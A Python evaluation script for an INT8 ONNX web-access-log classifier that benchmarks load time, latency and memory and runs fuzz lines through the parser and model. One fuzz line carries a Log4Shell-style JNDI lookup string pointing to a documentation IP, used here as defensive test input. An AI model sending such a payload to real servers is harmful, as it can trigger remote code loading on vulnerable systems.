"""Evaluate an exported INT8 ONNX bundle and verify CPU latency / RSS memory gates."""

from __future__ import annotations

import argparse
import json
import resource
import sys
import time
from pathlib import Path
from typing import Any

from log_ai.features import RollingWindowTracker, format_model_input
from log_ai.infer import OnnxLogClassifier
from log_ai.parser import MAX_LINE_BYTES, parse_access_line


def _peak_rss_mb() -> float:
    usage = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
    # macOS reports ru_maxrss in bytes; Linux reports kilobytes
    if sys.platform == "darwin":
        return round(usage / (1024 * 1024), 2)
    return round(usage / 1024, 2)


def benchmark_onnx_runtime(
    *,
    bundle_dir: Path,
    sample_texts: list[str],
    onnx_threads: int = 2,
    batch_size: int = 16,
    rss_gate_mb: float = 350.0,
    batch100_gate_seconds: float = 3.0,
) -> dict[str, Any]:
    """Measure INT8 ONNX load time, 100-line batch latency, peak RSS, and fuzz stability."""
    t_load0 = time.perf_counter()
    clf = OnnxLogClassifier(bundle_dir, onnx_threads=onnx_threads)
    load_s = round(time.perf_counter() - t_load0, 3)

    # Warmup on 4 samples
    if sample_texts:
        clf.predict_texts(sample_texts[:4], batch_size=min(4, batch_size))

    # Measure 100-line batch latency
    batch_100 = (sample_texts * ((100 // max(1, len(sample_texts))) + 1))[:100] if sample_texts else []
    t0 = time.perf_counter()
    if batch_100:
        clf.predict_texts(batch_100, batch_size=batch_size)
    latency_100_s = round(time.perf_counter() - t0, 3)

    # Fuzz stability check: >16 KiB line, raw binary bytes, unparseable garbage, padded UA
    tracker = RollingWindowTracker(window_seconds=60.0)
    fuzz_raw_lines = [
        b'192.0.2.9 - - [20/Nov/2026:00:44:05 +0000] "GET /' + (b"a" * MAX_LINE_BYTES) + b' HTTP/1.1" 400 0 "-" "-"',
        b'192.0.2.9 - - [20/Nov/2026:00:44:06 +0000] "Gh0st\xad\x00\xff\xfe\x01" 400 0 "-" "-"',
        b"\xff\xfe\x00completely unparseable garbage line",
        b'192.0.2.9 - - [20/Nov/2026:00:44:07 +0000] "GET /blog/ok HTTP/1.1" 200 10 "-" "'
        + (b"U" * 1000)
        + b' ${jndi:ldap://203.0.113.1/a}"',
    ]
    fuzz_records = [parse_access_line(raw, line_truncated=(i == 0)) for i, raw in enumerate(fuzz_raw_lines)]
    fuzz_windows = [tracker.observe(r) for r in fuzz_records]
    fuzz_preds = clf.predict_records(fuzz_records, fuzz_windows, batch_size=4)
    fuzz_ok = len(fuzz_preds) == len(fuzz_raw_lines)

    rss_mb = _peak_rss_mb()
    return {
        "onnx_threads": onnx_threads,
        "batch_size": batch_size,
        "load_seconds": load_s,
        "latency_100_lines_seconds": latency_100_s,
        "peak_rss_mb": rss_mb,
        "fuzz_passed": fuzz_ok,
        "gates": {
            "rss_under_limit": rss_mb <= rss_gate_mb,
            "latency_100_under_limit": latency_100_s <= batch100_gate_seconds,
            "fuzz_passed": fuzz_ok,
        },
    }


def evaluate_onnx_bundle(
    *,
    bundle_dir: Path,
    data_dir: Path,
    output_dir: Path | None = None,
    onnx_threads: int = 2,
    batch_size: int = 32,
    n_bootstrap: int = 200,
) -> dict[str, Any]:
    """Run separated suite evaluation + runtime gates on an exported INT8 ONNX bundle."""
    import pandas as pd

    from log_ai.evaluate import evaluate_separated_suites, format_evaluation_markdown
    from log_ai.train_slm import format_dataframe_texts

    clf = OnnxLogClassifier(bundle_dir, onnx_threads=onnx_threads)

    def _predict_df(df: pd.DataFrame) -> list[str]:
        texts = format_dataframe_texts(df, budget=clf.budget, fast_tokenizer=clf._slice_tokenizer)
        preds = clf.predict_texts(texts, batch_size=batch_size)
        return [p.label for p in preds]

    real_gold_arg = None
    gold_path = data_dir / "real_gold_test.parquet"
    if gold_path.is_file():
        gold_df = pd.read_parquet(gold_path)
        real_gold_arg = (gold_df, _predict_df(gold_df))

    real_silver_arg = None
    silver_path = data_dir / "real_silver_test.parquet"
    sample_texts: list[str] = []
    if silver_path.is_file():
        silver_df = pd.read_parquet(silver_path)
        real_silver_arg = (silver_df, _predict_df(silver_df))
        sample_texts = silver_df["text"].astype(str).head(100).tolist()

    syn_arg = None
    syn_path = data_dir / "synthetic_robustness_test.parquet"
    if syn_path.is_file():
        syn_df = pd.read_parquet(syn_path)
        syn_arg = (syn_df, _predict_df(syn_df))
        if not sample_texts:
            sample_texts = syn_df["text"].astype(str).head(100).tolist()

    if not sample_texts:
        sample_texts = [format_model_input(parse_access_line('192.0.2.1 - - [20/Nov/2026:00:00:00 +0000] "GET / HTTP/1.1" 200 10 "-" "UA"'), RollingWindowTracker().observe(parse_access_line('192.0.2.1 - - [20/Nov/2026:00:00:00 +0000] "GET / HTTP/1.1" 200 10 "-" "UA"')))]

    report = evaluate_separated_suites(
        model_name=f"int8-onnx:{clf.metadata.get('base_model', 'unknown')}",
        real_gold=real_gold_arg,
        real_silver=real_silver_arg,
        synthetic_robustness=syn_arg,
        n_bootstrap=n_bootstrap,
    )
    report["runtime_benchmark"] = benchmark_onnx_runtime(
        bundle_dir=bundle_dir,
        sample_texts=sample_texts,
        onnx_threads=onnx_threads,
        batch_size=16,
    )

    out_dir = output_dir or bundle_dir
    out_dir.mkdir(parents=True, exist_ok=True)
    (out_dir / "onnx_eval_report.json").write_text(
        json.dumps(report, indent=2) + "\n", encoding="utf-8"
    )
    (out_dir / "onnx_eval_report.md").write_text(
        format_evaluation_markdown(report), encoding="utf-8"
    )
    return report


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Evaluate INT8 ONNX bundle and verify CPU/RSS gates.")
    parser.add_argument("--bundle-dir", type=Path, default=Path("models/current"))
    parser.add_argument("--data-dir", type=Path, default=Path("data"))
    parser.add_argument("--onnx-threads", type=int, default=2)
    parser.add_argument("--batch-size", type=int, default=32)
    parser.add_argument("--runtime-only", action="store_true")
    args = parser.parse_args(argv)

    if args.runtime_only:
        sample = [
            '[WIN reqs=1/60s err_rate=0.00 auth_err=0 uniq_paths=1] [META path_len=10 query_len=0 ua_len=11 trunc=0 mid_sig=0] METHOD=GET PROTO=HTTP/1.1 STATUS=200 BYTES=1000 REF=none PATH=/blog/post QUERY=- UA=Mozilla/5.0'
        ] * 100
        res = benchmark_onnx_runtime(
            bundle_dir=args.bundle_dir,
            sample_texts=sample,
            onnx_threads=args.onnx_threads,
            batch_size=16,
        )
        print(json.dumps(res, indent=2))
        return 0

    from log_ai.evaluate import format_evaluation_markdown

    report = evaluate_onnx_bundle(
        bundle_dir=args.bundle_dir,
        data_dir=args.data_dir,
        onnx_threads=args.onnx_threads,
        batch_size=args.batch_size,
    )
    print(format_evaluation_markdown(report))
    print("\nRuntime benchmark:", json.dumps(report["runtime_benchmark"], indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
